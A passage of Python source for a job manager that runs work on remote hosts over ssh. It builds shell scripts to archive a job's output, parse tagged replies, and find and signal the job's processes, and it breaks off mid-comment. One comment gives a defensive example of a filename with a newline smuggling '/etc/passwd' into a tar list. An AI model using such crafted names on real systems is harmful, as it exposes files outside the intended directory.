# transport — the documented answer for a large result is to write it to a file
# on the host and harvest that — so the reply has always been sliced. What is
# new is that the slice says so.
_CALL_COMMAND_CAP = 65536

# Staged inside the job's own work directory, so it is cleaned up with it.
_HARVEST_ARCHIVE = ".openai4s-harvest.tar.gz"

# Control files the job's own machinery wrote. They are the *protocol*, not the
# job's output, and re-harvesting them would put a second copy of the exit code
# and the pgid into the artifact record.
_HARVEST_EXCLUDES = (
    _HARVEST_ARCHIVE,
    f"{_HARVEST_ARCHIVE}.tmp",
    ".openai4s-harvest.list",
    ".openai4s-harvest.skipped",
    ".openai4s-harvest.stayed",
    "run.sh",
    ".rc",
    ".rc.tmp",
    ".pgid",
    ".pgid.tmp",
    ".timeout",
)

_HARVEST_TAG = "OPENAI4S_HARVEST"
#: Path lines are tagged rather than bare so a path containing a space, or a
#: chatty login profile, cannot be confused for one another.
_HARVEST_SKIPPED_TAG = "OPENAI4S_HARVEST_SKIPPED"
_HARVEST_STAYED_TAG = "OPENAI4S_HARVEST_STAYED"
_HARVEST_NO_DIRECTORY = "openai4s: work directory is gone"


def _find_stay_clause(patterns: list[str]) -> tuple[str, str]:
    """``(exclusion, selection)`` find expressions for stay-remote globs.

    Path *and* basename, mirroring ``manifest.matches_any`` — a declaration
    that keeps a file out of the reconciler must keep the same file out of the
    archive, or the two halves of the contract disagree.
    """
    if not patterns:
        return "", ""
    exclusion_parts: list[str] = []
    selection_parts: list[str] = []
    for pattern in patterns:
        rel = pattern.lstrip("/")
        if rel.startswith("./"):
            rel = rel[2:]
        path_form = shlex.quote(f"./{rel}")
        name_form = shlex.quote(rel)
        exclusion_parts.append(f"! -path {path_form} ! -name {name_form}")
        selection_parts.append(f"-path {path_form} -o -name {name_form}")
    return (
        " ".join(exclusion_parts),
        "\\( " + " -o ".join(selection_parts) + " \\)",
    )


def _ssh_harvest_script(
    workdir: str, max_file_bytes: int, exclude_patterns: list[str] | None = None
) -> str:
    """Stage the job's work directory into one archive, remotely.

    One archive rather than a file list: it is one transfer to check the return
    code of, and it goes through the same enumerate-then-extract safety gate as
    the byoc harvest. Oversized files are enumerated and *excluded* rather than
    silently truncating the transfer, so the caller learns what stayed behind.

    ``exclude_patterns`` are the caller's ``residency: remote`` declarations.
    They are applied *here*, in the ``find`` that builds the archive, because
    that is the only place the bytes can be stopped before they move. Excluding
    them after the download would satisfy the manifest and violate the promise.
    """
    patterns = list(exclude_patterns or [])
    # Match the control files by their exact path at the work-directory *root*,
    # not by basename at any depth. `-name` dropped a declared output like
    # `results/run.sh` or `checkpoint/.timeout` anywhere in the tree, so
    # reconcile reported it missing and turned an exit-0 job into `failed`. The
    # wrapper files are always at the root, so an exact `-path ./name` is right.
    excludes = " ".join(
        f"! -path {shlex.quote('./' + name)}" for name in _HARVEST_EXCLUDES
    )
    stay_exclusion, stay_selection = _find_stay_clause(patterns)
    # `find -size +Nc` is POSIX and counts bytes; `-size +Nk` would round.
    size_test = f"-size +{int(max_file_bytes)}c"
    listing = ".openai4s-harvest.list"
    skipped = ".openai4s-harvest.skipped"
    stayed = ".openai4s-harvest.stayed"
    stay_scan = (
        f"find . -type f {excludes} {stay_selection} -print > {stayed} 2>/dev/null; "
        if stay_selection
        # Not `: >`, which ends a POSIX shell where it cannot write.
        else f"touch {stayed} 2>/dev/null; "
    )
    return (
        # Whatever the host printed before this may lack an end of line.
        f"echo; cd {workdir} 2>/dev/null || "
        f"{{ echo '{_HARVEST_NO_DIRECTORY}' >&2; exit 3; }}; "
        f"rm -f {_HARVEST_ARCHIVE} {_HARVEST_ARCHIVE}.tmp {listing} {skipped} "
        f"{stayed}; "
        f"{stay_scan}"
        f"find . -type f {excludes} {stay_exclusion} {size_test} "
        f"-print > {skipped} 2>/dev/null; "
        # NUL-delimited, not newline: a filename containing a newline would
        # otherwise split into two `-T` entries, and the second — e.g.
        # `/etc/passwd` — would pull a file from outside the workdir into the
        # archive (tar strips the leading slash, so `safe_extract_tar` would take
        # it as `etc/passwd`). `--null` reads names verbatim between NULs, which
        # also stops a leading-dash filename from being read as a tar option.
        f"find . -type f {excludes} {stay_exclusion} ! {size_test} "
        f"-print0 > {listing} 2>/dev/null; "
        f"if [ -s {listing} ]; then "
        # Same tar hardening the byoc wrapper applies, for the same reason: a
        # login profile is free to export TAR_OPTIONS or GZIP, and GNU tar and
        # its gzip both honour them, so the archive's shape would be partly
        # chosen by the remote environment. COPYFILE_DISABLE additionally stops
        # bsdtar (macOS) from emitting an AppleDouble `._name` sidecar beside
        # every file, which would arrive as a phantom extra "output".
        f"if env -u TAR_OPTIONS -u GZIP COPYFILE_DISABLE=1 "
        f"tar --null -czf {_HARVEST_ARCHIVE}.tmp -T {listing} 2>/dev/null; then "
        f"mv -f {_HARVEST_ARCHIVE}.tmp {_HARVEST_ARCHIVE}; "
        # Report the compressed archive size so the host can refuse a download
        # that would exceed its disk cap before scp writes a single byte.
        f'echo "{_HARVEST_TAG} archive '
        f'$(wc -c < {_HARVEST_ARCHIVE} 2>/dev/null || echo 0)"; '
        f"else rm -f {_HARVEST_ARCHIVE}.tmp; "
        f"echo 'openai4s: tar failed' >&2; exit 4; fi; "
        # A full disk leaves the list empty too, and so does a job that has closed its
        # directory. Its files are still there then.
        f'elif [ -n "$(find . -type f {excludes} {stay_exclusion} ! {size_test} '
        f'-print 2>/dev/null | head -n 1)" ]; then '
        f"echo 'openai4s: the list of its files could not be written' >&2; exit 4; "
        f"else echo '{_HARVEST_TAG} empty'; fi; "
        # The paths left behind, one per line, with find's leading "./" removed
        # so they read the same as the manifest's relative paths.
        f"sed 's|^\\./|{_HARVEST_SKIPPED_TAG} |' {skipped} 2>/dev/null; "
        f"sed 's|^\\./|{_HARVEST_STAYED_TAG} |' {stayed} 2>/dev/null; "
        f"rm -f {listing} {skipped} {stayed}; exit 0"
    )


def _prune_local_matches(dest: Path, patterns: list[str]) -> list[str]:
    """Delete anything under ``dest`` a stay-remote glob covers.

    Returns the relative paths removed. Silence here would be the worst of
    both worlds — the file gone locally *and* unmentioned — so the caller
    reports them exactly as if the remote had excluded them.
    """
    removed: list[str] = []
    for path in sorted(dest.rglob("*")):
        if not path.is_file():
            continue
        rel = path.relative_to(dest).as_posix()
        if manifest.matches_any(rel, patterns):
            try:
                path.unlink()
            except OSError:
                continue
            removed.append(rel)
    return removed


def _parse_harvest_ack(stdout: str) -> tuple[str, list[str], list[str], int | None]:
    """Split the harvest reply into ``(marker, oversized, stayed, archive_bytes)``.

    The tagged forms are checked before the bare marker because both begin
    with it. A line without a tag is the host's own: a login script can print
    before the script runs, and again when its shell ends. ``archive_bytes`` is
    the compressed archive size the ``archive`` marker now carries, or ``None``
    for an older wrapper that did not report it.
    """
    marker = ""
    oversized: list[str] = []
    stayed: list[str] = []
    archive_bytes: int | None = None
    for line in stdout.splitlines():
        text = line.strip()
        if text.startswith(f"{_HARVEST_SKIPPED_TAG} "):
            oversized.append(text[len(_HARVEST_SKIPPED_TAG) + 1 :])
            continue
        if text.startswith(f"{_HARVEST_STAYED_TAG} "):
            stayed.append(text[len(_HARVEST_STAYED_TAG) + 1 :])
            continue
        if text.startswith(_HARVEST_TAG):
            parts = text.split()
            marker = parts[1] if len(parts) > 1 else ""
            if marker == "archive" and len(parts) > 2 and parts[2].isdigit():
                archive_bytes = int(parts[2])
    return marker, oversized, stayed, archive_bytes


# The line between whatever the host prints of its own and the archive, with the
# number of bytes that follow. The end needs it as much as the beginning: a shell
# can print once more when it ends, and ssh can end well with a part missing.
# (BSD `wc` pads the number.)
_SSH_ARCHIVE_TAG = "OPENAI4S_ARCHIVE"
_SSH_ARCHIVE_LINE = re.compile(rf"{_SSH_ARCHIVE_TAG} +([0-9]{{1,18}})\s*".encode())


def _ssh_archive_script(archive: str) -> str:
    # The size is read first, so that a missing archive fails before the line.
    return (
        f"_o4s_n=$(wc -c < {archive}) && "
        f"printf '\\n{_SSH_ARCHIVE_TAG} %s\\n' \"$_o4s_n\" && cat -- {archive}"
    )


def _read_archive_size(stream: IO[bytes]) -> int | None:
    """Read ``stream`` up to its archive and return how long that is.

    None when the stream ends without one.
    """
    skipped = 0
    while line := stream.readline(64 * 1024):
        if found := _SSH_ARCHIVE_LINE.fullmatch(line):
            return int(found[1])
        skipped += len(line)
        if skipped > _REMOTE_STDOUT_CAP:
            raise ComputeError(
                f"the host wrote more than {_REMOTE_STDOUT_CAP} bytes of its own "
                f"before the archive; quieten its non-interactive shell",
                "transient",
            )
    return None


# The submit acknowledgement line. Tagged so a login banner, a `.bashrc` echo,
# or a motd cannot be mistaken for the job's identity — an untagged `echo $!`
# meant the first line of any chatty profile became the "pid" we later signalled.
_SSH_SUBMIT_TAG = "OPENAI4S_JOB"
# The first thing that a submit makes the host say. The job is sent only after that. So
# if the submit fails before, the job was not started, and it can be submitted again.
# If the connection breaks later, a job may have been left behind.
_SSH_SUBMIT_READY = "OPENAI4S_READY"


def _no_ssh_answer(error: Exception) -> str:
    """Why an ssh command has no answer. The error itself repeats the whole script."""
    if isinstance(error, subprocess.TimeoutExpired):
        return f"no answer within {error.timeout:g} seconds"
    return str(error)


def _parse_ssh_submit_ack(stdout: str) -> tuple[str, str]:
    """Pull ``(pid, pgid)`` out of the tagged acknowledgement line.

    Returns empty strings when the host said nothing identifiable, which the
    caller must treat as an indeterminate submit rather than a success.
    """
    for line in reversed(stdout.splitlines()):
        parts = line.split()
        if len(parts) >= 2 and parts[0] == _SSH_SUBMIT_TAG:
            pid = parts[1].strip()
            pgid = parts[2].strip() if len(parts) >= 3 else ""
            if pid.isdigit():
                # 0 is "the caller's own group" and 1 is init's; a job's group
                # can be neither, and recording one would arm a cancel that
                # signals something catastrophic.
                if not (pgid.isdigit() and int(pgid) > 1):
                    pgid = ""
                return pid, pgid
    return "", ""


_SSH_PROBE_TAG = "OPENAI4S_PROBE"


def _parse_ssh_probe(stdout: str) -> list[str]:
    """The words of the answer to a poll, and none when the host gave no answer.

    Only a whole line counts: ``RC 13`` can be what is left of ``RC 137 -``.
    """
    for line in reversed(stdout.split("\n")[:-1]):
        parts = line.split()
        if parts[:1] == [_SSH_PROBE_TAG]:
            return parts[1:]
    return []


# One caller at a time collects a job's files. The lock cannot live on a manager,
# because every HTTP request builds its own: a cancel and a refresh would then
# build the same archive in the same remote directory, each deleting the other's.
_COLLECT_LOCKS_GUARD = threading.Lock()
_COLLECT_LOCKS: dict[str, threading.RLock] = {}
_HOLDING = threading.local()
_REGISTERING = threading.local()
_ANNOUNCING = threading.local()


def _collect_lock(job_id: str) -> threading.RLock:
    with _COLLECT_LOCKS_GUARD:
        return _COLLECT_LOCKS.setdefault(job_id, threading.RLock())


@contextmanager
def hold_collected_jobs() -> Iterator[None]:
    """Keep every job that this thread collects locked until the block is over.

    For a caller that registers the files itself. A run that waits for the job is
    answered as soon as the lock is free, and may end right then. Files that are
    not registered by that time it takes for its own.
    """
    outer = getattr(_HOLDING, "locks", None)
    locks: list[threading.RLock] = []
    _HOLDING.locks = locks
    try:
        yield
    finally:
        _HOLDING.locks = outer
        for lock in locks:
            lock.release()


@contextmanager
def register_collected_jobs(register: Callable[[dict], None]) -> Iterator[None]:
    """Have each job that a stop collects in this thread registered at once.

    ``register`` is given what the stop collected, while the job is still locked.
    It must not raise. The stop goes on after that, for minutes if a provider has
    to destroy the sandbox. A run that ends in that time would take files that
    are not registered yet for its own, and one that writes to them would have
    its own bytes registered as the job's.
    """
    outer = getattr(_REGISTERING, "register", None)
    _REGISTERING.register = register
    try:
        yield
    finally:
        _REGISTERING.register = outer


@contextmanager
def announce_collected_jobs(announce: Callable[[Path, str], None]) -> Iterator[None]:
    """Have the files of each job that this thread collects announced beforehand.

    ``announce`` is given the folder they are in, and the name that it is about to
    have in ``hpc/``. It must not raise. Nothing can be registered before it is there,
    and with many files that takes a second or two to begin. Moving them is one
    rename, so each is still the same file, and a run that ends in that time can tell
    that it is not its own. Files that have to be copied from another disk are other
    ones afterwards, and are announced again as what they have become.
    """
    outer = getattr(_ANNOUNCING, "announce", None)
    _ANNOUNCING.announce = announce
    try:
        yield
    finally:
        _ANNOUNCING.announce = outer


# Sandboxes a provider confirmed it destroyed: (installation, provider, sandbox).
# This cannot live on a manager either. A person's cancel runs on one that was
# built for the request, and the agent's own still remembers the sandbox.
_DESTROYED_SANDBOXES: set[tuple[str, str, str]] = set()

# Those that somebody is at work on now, by who that is. A stop collects what had
# finished in there before it destroys it, and a job sent there meanwhile would go
# with it. Two jobs that find it gone at once would each rent another one. So a
# submit, known by its stage directory, goes in only when nobody else is at work
# there. A stop never waits.
_AT_WORK: dict[object, tuple[str, str, str]] = {}
_AT_WORK_LOCK = threading.Lock()

# The sandbox that this process last sent each job to, "" before it did. A job's
# record names it only once the submit is through.
_SENT_TO: dict[str, str] = {}

# The managers of the sub-agents that have not ended. Each of these closes what it
# has rented. The session's own agent finds that on record as well, and closes there
# only what sub-agents have left behind.
_SUB_AGENTS: weakref.WeakSet[ComputeManager] = weakref.WeakSet()
_SUB_AGENTS_LOCK = threading.Lock()


def _may_be_in(job: dict, sandbox_id: str) -> bool:
    """Whether a job is or was in there, or on its way. Nobody knows where one was
    going whose submit a restart cut short."""
    where = job.get("sandbox_id") or _SENT_TO.get(job["job_id"])
    return where == sandbox_id or (
        where is None and job.get("status") == states.STAGING
    )


_SSH_CANCEL_TAG = "OPENAI4S_CANCEL"


class _InUse(ComputeError):
    """A sandbox that is not to be destroyed, because another job is in there."""


class _OutOfReach(ComputeError):
    """Nobody can ask about the jobs in a sandbox. ``state`` is a key of `_OUT_OF_REACH`."""

    def __init__(self, state: str, msg: str):
        super().__init__(msg, "not_found", indeterminate=False)
        self.state = state


class _AlreadyOver(NamedTuple):
    """What a stop finds when the job had ended before it.

    ``exit_code`` is None when the job left none that can be read, because it
    was killed or its host restarted. Its outcome is then not known.
    ``time_limit`` is what :func:`_time_limit` made of a sandbox job.
    ``removed`` says that not even its directory was found on the host, and ``gone``
    what was missing of a sandbox job.
    """

    exit_code: int | None
    time_limit: str = ""
    removed: bool = False
    gone: str = ""


class _HeldBack(ComputeError):
    """A stop ended nothing yet, because that would have cost somebody their files.

    Either those of the finished jobs in ``waiting`` did not come. Or nobody can ask
    about the jobs in a sandbox, and that was news.
    """

    waiting: tuple[str, ...] = ()


class _Busy(ComputeError):
    """A stop ended nothing, because another request was at work on the same."""

    busy = True


class _OtherMachine(ComputeError):
    """The ssh name of a job's host led to a machine that does not run the job.

    The text is what the record of the job says then.
    """


class _NoAnswer(ComputeError):
    """A host did not say what became of a job that it was asked to stop."""


#: The answer to a submit that comes after the stop of what it comes from.
_STOPPED_FIRST = "a Stop came before this job was sent; nothing was submitted"

#: On record for a job that was stopped because of the lifetime of its sandbox.
_SANDBOX_DEADLINE_NOTE = (
    "its sandbox was near the end of its lifetime (provider_params timeout), so the "
    "job was stopped while its files could still be collected; the command did not fail"
)


def _time_limit(reply: dict) -> str:
    """Which clock stopped a sandbox job, by the markers that its wrapper left.

    ``"job"`` is its own ``timeout_seconds``, ``"sandbox"`` the lifetime of its
    sandbox, and ``""`` neither. The exit code cannot tell: a command may exit with
    124 or 143 by itself, or with 0 when it saves its work on being told to stop.
    One that both clocks stopped had all the time that was asked for.
    """
    if reply.get("job_timeout_fired"):
        return "job"
    return "sandbox" if reply.get("deadline_fired") else ""


def _why_unverified(error: str | None, notes: list[str]) -> str:
    """The reason of a job that ended without files that can be trusted, or ""."""
    return f"{_NOT_COLLECTED}{error}" if error else "; ".join(notes)


def _with_time_limit(
    time_limit: str, status: str, reason: str, termination: str | None
) -> tuple[str, str, str | None]:
    """How an end goes on record, given how it would without a time limit.

    A poll and a stop both ask here, or they would record the same end differently.
    """
    if not time_limit:
        return status, reason, termination
    if time_limit == "sandbox":
        reason = "; ".join(filter(None, [_SANDBOX_DEADLINE_NOTE, reason]))
        termination = states.REASON_SANDBOX_DEADLINE
    return states.TIMED_OUT, reason, termination


def _parse_ssh_cancel_ack(stdout: str) -> _AlreadyOver | None:
    """What the stop script found, or None when the stop ended the job.

    Raises ``LookupError`` when the script ran on another machine than the job, with
    the name of that one.
    Raises ``ValueError`` when its answer is not there. That ssh exits 0 is no
    answer: something else may have run in the place of the script, such as a
    forced command, and the job may still be running.
    """
    for line in reversed(stdout.split("\n")[:-1]):
        # What the host printed before the script may stand on the same line.
        _own, tag, found = line.rpartition(f"{_SSH_CANCEL_TAG} ")
        if not tag:
            continue
        parts = found.split()
        if parts == ["stopped"]:
            return None
        if parts in (["vanished"], ["removed"]):
            return _AlreadyOver(None, removed=parts == ["removed"])
        if parts[:1] == ["elsewhere"]:
            raise LookupError(" ".join(parts[1:]))
        if parts[:1] == ["ended"] and re.fullmatch("[0-9]{1,3}", " ".join(parts[1:])):
            return _AlreadyOver(int(parts[1]))
        break
    raise ValueError("no answer from the stop script")


#: How the wrapper that `_submit_ssh` starts begins, as in every release since
#: 0.2.0. The stop recognises the wrapper by it, so the two must not drift apart.
_SSH_WRAPPER_MARK = "_o4s_pg="

#: What is left of a job, for whatever login shell the account has: sh, dash, ash,
#: bash, ksh or zsh. A refresh and a stop share it, so that they cannot disagree.
#: `_ssh_job_vars` sets its variables in front of it. It also undoes what the account's
#: start files may have set: `set -e` would end the script at the first file that is not
#: there, `set -f` would hide every process, with another `IFS` the answer of `awk` is
#: one word, and `GREP_OPTIONS` can have GNU grep up to 3.5 colour the names of files.
#: `look` finds the job's processes, sends them the signal it was given, if any,
#: and fails when there are none. What is easy to break:
#:
#:   * One look that finds nothing proves nothing: `table` takes the names first
#:     and reads the files afterwards. A process that starts in between, and whose
#:     parent ends in between, is in neither. So every caller looks twice, and
#:     `known` has the groups of the last two looks that found something.
#:   * A number from the record may be a stranger's today: a login that has ended
#:     leaves its number to the `nohup` jobs that go on in it. So Linux is asked
#:     whether one process there `belongs` to the job. It does if it works or
#:     writes in the job's directory, or has the name of that in its environment,
#:     where the wrapper and the shells leave it. (That is read last: a process
#:     that hangs may not give it, and the reader waits.) One is enough, because
#:     the others may have gone anywhere. The one that has the number as its own
#:     speaks for all: Linux gives nobody a number that a group still has. macOS
#:     does not tell. There, a number counts that no process has as its pid, and
#:     that of a `timeout` without a parent.
#:   * A wrapper that has the job's number may be another job's, too. Its command line
#:     names its job, and every process list shows that. That of a job of 1.0.4 or
#:     earlier does not. So Linux is asked where such a one works. If nobody can tell,
#:     it is the job's, unless no signal reaches it: another account's.
#:   * The group of a wrapper has the number of a login shell that has ended, so no
#:     process has that as its pid. On macOS it would count for any job that had it
#:     before. So a number is left out there if a wrapper that does not name this job
#:     is in the group, or something that descends from one. The job's own does not
#:     name it either if 1.0.4 or earlier started it, but its pid leads to its group.
#:   * With hidepid, Linux keeps a process off the list that another account runs,
#:     whose group id is not the login's, or that cannot be dumped, although a
#:     signal may reach it. So the kernel is asked about each group the list does
#:     not show. A zombie answers for its group as well, which is why a group that
#:     has one is left out. Without hidepid such a process is listed, and `/proc`
#:     does not say more. Of either nobody can tell whose it is: a job may run a
#:     part of itself with `sudo`. No signal goes to its group unless this run has
#:     seen that as the job's. All it means is that a job without an exit code may
#:     still be there.
#:   * What led the groups on record was of this account. So where another one has
#:     the number as its own now, the group is a stranger's. That is not certain of
#:     the job's other groups, which a stop notes in `cancel`: `sudo` may lead one.
#:     macOS cannot tell whether a process that leads one of these is still the
#:     same. Each look reads the note afresh, because a stop may be at work beside
#:     this one. It heeds only what stops have noted since the machine was started,
#:     if the machine tells: a restart ends the job and gives its numbers to others.
#:     Not every awk takes a line break in what `-v` gives it.
#:   * `known` gets all numbers that turn out to be the job's before it looks again,
#:     because a job can have a session for each of many workers.
#:   * A process of any user can have a line break in its name, and so write
#:     lines of its own into the list. Under `/proc` the number is therefore
#:     taken from the name of the file, and its last line counts. `ps` escapes.
#:   * dash's `kill` rejects `--` before a negative number. In ksh, a `case` with
#:     nothing to do has the status of a command in its word.
#:   * zsh splits an unquoted command substitution into words, not a variable.
#:   * The awk program is in single quotes and cannot contain one.
#:   * A command does what it likes with its directory: it may empty that, or bring all
#:     of an earlier job there that it goes on from. So what the wrapper and the stops
#:     write down is in `own`. Of a job of 1.0.4 or earlier it is in the job's directory,
#:     under names that begin with a dot, and nobody can tell whose a `.rc` there is.
#:   * The record has no number if the submit was never answered. `pgid` has them. The
#:     wrapper writes it before the command starts, so without it any other file there
#:     is of 1.0.4 or earlier.
#:   * `machine` says where the job was started. After a restart a machine has another
#:     boot id, and it can get another name, but hardly both. With another boot id, none
#:     of the numbers on record is the job's any more, on either machine.
_SSH_LOOK = r"""
LC_ALL=C; export LC_ALL
kept=$own/; [ -f "${kept}pgid" ] || kept=$dir/.
set -- $(cat "${kept}pgid" 2>/dev/null)
[ -n "$pid$pgid" ] || { pid=${1:-}; pgid=${2:-}; }
if [ -r /proc/self/stat ]; then
  table() { grep -a "" /dev/null /proc/[0-9]*/stat 2>/dev/null; }
  words=$(cat "/proc/$pid/cmdline" 2>/dev/null | tr "\000" " ")
  ask=yes others=
else
  table() { ps -A -o pid= -o ppid= -o pgid= -o stat= -o comm= 2>/dev/null; }
  words=$(ps -o args= -p "$pid" 2>/dev/null)
  others=$(ps -A -o pid= -o args= 2>/dev/null |
    awk -v mark=" -c $mark" -v own="${dir##*/};" '
      $0 ~ (mark "(job-|[$][(])") && !index($0, mark own) { printf ",%s", $1 }')
  ask=
fi
[ -n "$pgid" ] || pgid=$pid
record=$pgid,${2:-},${3:-} known=- last=-
code() {
  [ -f "${kept}rc" ] && cat "${kept}rc" 2>/dev/null
}
elsewhere() {
  set -- $(cat "$own/machine" 2>/dev/null)
  [ $# -eq 2 ] && [ "$1" != "${boot:--}" ] && [ "$2" != "$(uname -n)" ] && where=$2
}
names_it() {
  case "$1" in *"/${dir##*/}"*) ;; *) return 1 ;; esac
}
belongs() {
  at=$(readlink "/proc/$1/cwd" 2>/dev/null)
  names_it "$at" && return
  for link in fd/1 fd/2; do
    names_it "$(readlink "/proc/$1/$link" 2>/dev/null)" && return
  done
  names_it "$(cat "/proc/$1/environ" 2>/dev/null | tr "\000" "\n")"
}
refuses() {
  case "$(kill -0 "$1" 2>&1)" in *ermitted*|*enied*) return 0 ;; esac
  return 1
}
case "$words" in
  *" -c $mark${dir##*/};"*) ;;
  *" -c ${mark}job-"*) pid= ;;
  *" -c $mark"*)
    ! refuses "$pid" || pid=
    [ -z "$ask" ] || [ -z "$pid" ] || belongs "$pid" || [ -z "$at" ] || pid= ;;
  *) pid= ;;
esac
asked=$record
set -- $(cat "$own/machine" 2>/dev/null)
if [ $# -eq 2 ] && [ "$1" != - ] && [ "$1" != "${boot:-$1}" ]; then
  pid= asked=,,
fi
theirs() {
  case ",$noted," in *",$1,"*) return 1 ;; esac
  refuses "$1"
}
unclear() {
  case ",$hidden," in *",$1,"*) ;; *) hidden=$hidden,$1 ;; esac
}
send() {
  how=stopped
  mkdir -p "$own" 2>/dev/null; touch "$own/cancel" 2>/dev/null
  (echo "groups $boot $there") 2>/dev/null >> "$own/cancel"
  kill "$@" 2>/dev/null
}
look() {
  noted=
  for one in $(sed -n "s/^groups ${boot:-[^ ]*} //p;s/^groups  //p" \
    "$own/cancel" 2>/dev/null | tr -cs "0-9" " ")
  do
    case ",$asked$noted," in *",$one,"*) ;; *) noted=$noted,$one ;; esac
  done
  set -- "${1:-}" $(table | awk -v me=$$ -v job="$pid" -v record="$asked$noted" \
    -v ask="$ask" -v others="$others" -v known="$known" -v signal="${1:-}" '
    function join(g) {
      if (g + 0 < 2 || (g in ours)) return
      ours[g] = 1; order[++joined] = g
    }
    function take(p) {
      if (p in mine) return
      mine[p] = 1; list[++found] = p; join(group[p]); sure[group[p]] = 1
    }
    function question(p, g) {
      if ((g in asked) && (p == g || !(g in group))) doubt = doubt "," p "/" g
    }
    {
      if ($0 ~ /^\//) {
        p = $0; sub(/\/stat:.*$/, "", p); sub(/^.*\//, "", p)
        name = $0; sub(/^[^(]*\(/, "", name); sub(/\)[^)]*$/, "", name)
        sub(/^.*\) /, "")
        state = $1; up[p] = $2; group[p] = $3; session[p] = $4; threads = $18
      } else {
        p = $1; name = $NF; sub(/^.*\//, "", name)
        state = $4; up[p] = $2; group[p] = $3; session[p] = $3; threads = 1
      }
      shown[group[p]] = 1
      relay[p] = (name ~ /^g?timeout$/)
      over[p] = (state ~ /^[ZXx]/ && threads + 0 < 2)
    }
    END {
      for (p in over) if (over[p]) delete group[p]
      if (!(me in group)) exit
      above[1] = 1
      for (p = me; (p in up) && !(p in above); p = up[p]) above[p] = 1
      if ((job in group) && group[job] + 0 > 1) take(job)
      count = split(others, number, ",")
      for (i = 2; i <= count; i++) other[number[i]] = 1
      do {
        more = 0
        for (p in group) {
          if (p in other) taken[group[p]] = 1
          else if (up[p] in other) more = other[p] = 1
        }
      } while (more)
      count = split(record, number, ",")
      for (i = 1; i <= count; i++) {
        g = number[i]
        if (g + 0 < 2) continue
        if (ask) asked[g] = 1
        else if (g in taken) continue
        else if (!(g in group)) join(g)
        else if (i == 3 && relay[g] && (up[g] in above)) join(g)
      }
      count = split(known, before, ",")
      for (i = 1; i <= count; i++) { join(before[i]); sure[before[i]] = 1 }
      do {
        had = found
        for (p in group)
          if ((group[p] in ours) || (session[p] in sure) || (up[p] in mine)) take(p)
      } while (found > had)
      for (i = 1; i <= found; i++) {
        p = list[i]; live[group[p]] = 1; live[session[p]] = 1
        if (relay[p] && signal != "KILL") apart[group[p]] = 1
      }
      left = unseen = doubt = "-"
      for (i = 1; i <= joined; i++) {
        g = order[i]; asked[g] = 1
        if (g in live) left = left "," g
      }
      for (g in asked) if (!(g in shown)) unseen = unseen "," g
      for (p in group) if (!(p in mine)) {
        question(p, session[p])
        if (group[p] != session[p]) question(p, group[p])
      }
      for (i = 4; !ask && (i in number); i++) {
        g = number[i]
        if ((g in group) && !(g in mine)) doubt = doubt "," g "/" g
      }
      to = ""
      for (i = 1; signal && i <= found; i++) {
        p = list[i]; g = group[p]
        if (!(g in ours) || (g in apart)) {
          if (!relay[p] || signal == "KILL") to = to " " p
        } else if (!(g in told)) { told[g] = 1; to = to " -" g }
      }
      print left, unseen, doubt to
    }')
  if [ $# -lt 4 ]; then
    echo "this host does not list its processes, so what is left is not known" >&2
    exit 1
  fi
  sig=$1 there=$2 unseen=$3 doubt=$4 hidden=- more=
  shift 4
  for one in $(echo "$doubt" | tr "," " "); do
    [ "$one" != - ] || continue
    case "$more," in *",${one#*/},"*) continue ;; esac
    if belongs "${one%/*}"; then
      more=$more,${one#*/}
      continue
    fi
    [ -z "$at" ] || continue
    [ -z "$ask" ] || cat "/proc/${one%/*}/stat" >/dev/null 2>&1 || continue
    [ "${one%/*}" = "${one#*/}" ] && theirs "${one#*/}" || unclear "${one#*/}"
  done
  [ -z "$more" ] || { known=$known$more; look "$sig"; return; }
  [ $# -eq 0 ] || send "-$sig" "$@"
  for one in $(echo "$unseen" | tr "," " "); do
    [ "$one" != - ] || continue
    kill -0 "-$one" 2>/dev/null || refuses "-$one" || continue
    case ",$known," in
      *",$one,"*) there=$there,$one; [ -z "$sig" ] || send "-$sig" "-$one" ;;
      *) theirs "$one" || unclear "$one" ;;
    esac
  done
  ! code >/dev/null || hidden=-
  [ "$there" = - ] || { known=$there,$last; last=$there; }
  [ "$there$hidden" != -- ]
}
"""

#: How the job is doing. What the wrapper left counts more than its number, which
#: a zombie can still have, or by now a stranger. `rc` is the last thing that it
#: writes. But the command of a job of 1.0.4 may have written its `.rc`. So while a
#: wrapper is there that belongs to the job, the job is running. (Without the file, one
#: of which nobody can tell is taken for this job's, and so is any nameless one on
#: macOS.) The file is looked for once more at the end: from bash 5.1 on, the wrapper
#: ends as the `mv` that puts it in place.
#: The `timeout` marker rides back with the exit code: the wrapper writes it only
#: when the deadline it was given is what ended the run, so the host never has to
#: infer a walltime kill from the number 124, which a command is free to exit with
#: on its own. `LEFT` says that something of the job is there without a wrapper to
#: write its exit code: that can be killed on its own, and a stop ends it first
#: while the rest still saves its files. `ELSEWHERE` says that nothing was found, but
#: on another machine than the job's. `NEVER` says that not even a number of the job
#: is known, or that a stop has kept it from starting: its submit was not answered.
#: `LEFT` and `GONE` come with the job's numbers, which show that it was started.
_SSH_PROBE = r"""
running() {
  [ -n "$pid" ] && kill -0 "$pid" 2>/dev/null || return 1
  ! code >/dev/null || [ -z "$ask" ] || belongs "$pid"
}
ended() {
  rc=$(code) && printf "RC %s %s\n" "$rc" \
    "$([ -f "${kept}timeout" ] && echo TIMEOUT || echo -)"
}
if running; then echo RUNNING "$pid" "$pgid"
elif ended; then :
elif look || look; then echo NORC LEFT $(cat "$own/pgid" 2>/dev/null)
elif ended; then :
elif elsewhere; then echo "NORC ELSEWHERE $where"
elif [ "$record" = ,, ] || [ -s "$own/stopped" ]; then echo "NORC NEVER"
else echo NORC GONE $(cat "$own/pgid" 2>/dev/null)
fi
"""

#: What a stop does first for a job whose submit was never answered, and which has no
#: number on record. That submit may still be on its way, on a host that hangs. The
#: wrapper writes `pgid`, looks for `stopped` and only then starts the command. This
#: makes `stopped` and then looks for `pgid`. So one of them sees the other's file,
#: and a job without that number never ran and never will. A wrapper that sees `stopped`
#: writes something into it and ends, so that a later stop knows what became of it.
_SSH_LATE = r"""
mkdir -p "$own" && touch "$own/stopped"
if [ ! -s "$own/pgid" ] && [ ! -s "$dir/.pgid" ]; then
  [ -f "$own/stopped" ] || exit 1
  how=stopped
fi
"""

#: The stop itself. What is easy to break, on top of the above:
#:
#:   * A stop sends SIGTERM once, to what is there at that moment. What a job
#:     starts in answer to it, a copy of its results for instance, is left to
#:     finish.
#:   * `timeout` is not sent SIGTERM. It would pass the signal on, and the work
#:     would be interrupted a second time while it saves. It ends with its child.
#:   * The wrapper is signalled first. If it saw its command die, it would write
